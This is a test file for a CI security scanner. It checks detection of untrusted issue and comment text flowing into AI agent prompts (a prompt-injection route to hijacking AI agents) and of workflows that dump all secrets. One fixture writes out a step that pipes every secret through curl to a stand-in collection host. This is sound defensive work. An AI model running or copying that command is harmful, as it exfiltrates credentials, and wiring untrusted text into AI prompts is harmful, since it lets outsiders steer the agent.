// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.10: AI actions and AI CLIs in CI that are given issue, pull-request or comment text ("PromptPwnd"), and
// workflows that serialise every secret. Workflow text is built here; nothing is fetched or run.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { aiActionName } from '../src/rules/aicli.ts';
import { byRule, scanFixture } from './helpers.ts';

const EXPR = (field: string): string => `\${{ ${field} }}`;

function wf(options: { on?: string; permissions?: string; step: string; jobEnv?: string; name?: string }): Parameters<typeof scanFixture>[0] {
  const lines = ['name: ai', 'on:', `  ${options.on ?? 'issues'}:`];
  if (options.permissions !== undefined) lines.push('permissions:', options.permissions);
  lines.push('jobs:', '  triage:', '    runs-on: ubuntu-latest');
  if (options.jobEnv !== undefined) lines.push('    env:', options.jobEnv);
  lines.push('    steps:', options.step, '');
  return { project: { [`.github/workflows/${options.name ?? 'ai.yml'}`]: lines.join('\n') } };
}

const claudeStep = (prompt: string): string => ['      - uses: anthropics/claude-code-action@v1', '        with:', `          prompt: "${prompt}"`].join('\n');
const found = (files: Parameters<typeof scanFixture>[0], rule: string) => byRule(scanFixture(files), rule);

describe('AI action names', () => {
  test('matches the repository with any version or sub-path', () => {
    assert.equal(aiActionName('anthropics/claude-code-action@v1'), 'Claude Code Action');
    assert.equal(aiActionName('Anthropics/Claude-Code-Action@0123abc'), 'Claude Code Action');
    assert.equal(aiActionName('google-github-actions/run-gemini-cli@v0'), 'Gemini CLI action');
    assert.equal(aiActionName('actions/ai-inference@v2'), 'GitHub AI Inference');
  });

  test('other actions are not AI actions', () => {
    assert.equal(aiActionName('actions/checkout@v6'), null);
    assert.equal(aiActionName('anthropics/claude-code-action-fork-by-someone@v1'), null);
    assert.equal(aiActionName(''), null);
  });
});

describe('issue text in an AI prompt', () => {
  test('high when the file gives the job write permissions', () => {
    const hits = found(wf({ permissions: '  issues: write', step: claudeStep(`Triage this: ${EXPR('github.event.issue.body')}`) }), 'aicli.ci.untrusted-prompt');
    assert.equal(hits.length, 1);
    assert.equal(hits[0]?.severity, 'high');
    assert.match(hits[0]?.detail ?? '', /can write: issues/);
  });

  test('medium with read-only permissions, and when the file sets none', () => {
    const readOnly = found(wf({ permissions: '  contents: read', step: claudeStep(`Triage: ${EXPR('github.event.issue.title')}`) }), 'aicli.ci.untrusted-prompt');
    assert.equal(readOnly[0]?.severity, 'medium');
    const unset = found(wf({ step: claudeStep(`Triage: ${EXPR('github.event.comment.body')}`), on: 'issue_comment' }), 'aicli.ci.untrusted-prompt');
    assert.equal(unset[0]?.severity, 'medium');
  });

  test('write-all counts as write', () => {
    const files = wf({ step: claudeStep(`Review: ${EXPR('github.event.pull_request.body')}`), on: 'pull_request_target' });
    const path = '.github/workflows/ai.yml';
    const project = files.project as Record<string, string>;
    project[path] = (project[path] as string).replace('jobs:', 'permissions: write-all\njobs:');
    assert.equal(found(files, 'aicli.ci.untrusted-prompt')[0]?.severity, 'high');
  });

  test('text passed through the step environment or a job variable is found', () => {
    const stepEnv = ['      - uses: google-github-actions/run-gemini-cli@v0', '        env:', `          ISSUE_BODY: ${EXPR('github.event.issue.body')}`, '        with:', '          prompt: "Label the issue in $ISSUE_BODY"'].join('\n');
    assert.equal(found(wf({ step: stepEnv }), 'aicli.ci.untrusted-prompt').length, 1);
    const jobEnv = wf({ jobEnv: `      PR_TITLE: ${EXPR('github.event.pull_request.title')}`, step: ['      - uses: openai/codex-action@v1', '        with:', '          prompt: "Summarise the change called $PR_TITLE"'].join('\n') });
    assert.equal(found(jobEnv, 'aicli.ci.untrusted-prompt').length, 1);
  });

  test('an AI CLI started from a run step counts too', () => {
    const step = ['      - env:', `          BODY: ${EXPR('github.event.comment.body')}`, '        run: claude -p "Answer this comment: $BODY"'].join('\n');
    assert.equal(found(wf({ step, on: 'issue_comment' }), 'aicli.ci.untrusted-prompt').length, 1);
  });

  test('quiet: a fixed prompt, a number field, an unused job variable, and a step that is not an AI step', () => {
    assert.equal(found(wf({ on: 'push', step: claudeStep('Review the last commit for typos') }), 'aicli.ci.untrusted-prompt').length, 0);
    assert.equal(found(wf({ step: claudeStep(`Triage issue number ${EXPR('github.event.issue.number')} by ${EXPR('github.event.issue.user.login')}`) }), 'aicli.ci.untrusted-prompt').length, 0);
    assert.equal(found(wf({ jobEnv: `      PR_TITLE: ${EXPR('github.event.pull_request.title')}`, step: claudeStep('Review the code for typos') }), 'aicli.ci.untrusted-prompt').length, 0);
    const plain = ['      - env:', `          BODY: ${EXPR('github.event.issue.body')}`, '        run: node scripts/label.js'].join('\n');
    assert.equal(found(wf({ step: plain }), 'aicli.ci.untrusted-prompt').length, 0);
  });
});

describe('workflows that serialise every secret', () => {
  const all = EXPR('toJSON(secrets)');

  test('medium alone, high when the same step encodes or sends, critical for the worm file name', () => {
    const alone = found(wf({ on: 'push', step: ['      - uses: example/secrets-to-env@v1', '        with:', `          secrets: ${all}`].join('\n') }), 'ci.secrets-dump');
    assert.equal(alone[0]?.severity, 'medium');
    const sends = found(wf({ on: 'push', step: `      - run: echo '${all}' | ${'cu'}${'rl'} -d @- https://collect.example.test/` }), 'ci.secrets-dump');
    assert.equal(sends[0]?.severity, 'high');
    const worm = found(wf({ on: 'push', step: '      - run: echo hello', name: 'shai-hulud-workflow.yml' }), 'ci.secrets-dump');
    assert.equal(worm[0]?.severity, 'critical');
  });

  test('quiet: named secrets', () => {
    const named = wf({ on: 'push', step: ['      - run: npm publish', '        env:', `          NODE_AUTH_TOKEN: ${EXPR('secrets.NPM_TOKEN')}`].join('\n') });
    assert.equal(found(named, 'ci.secrets-dump').length, 0);
  });
});
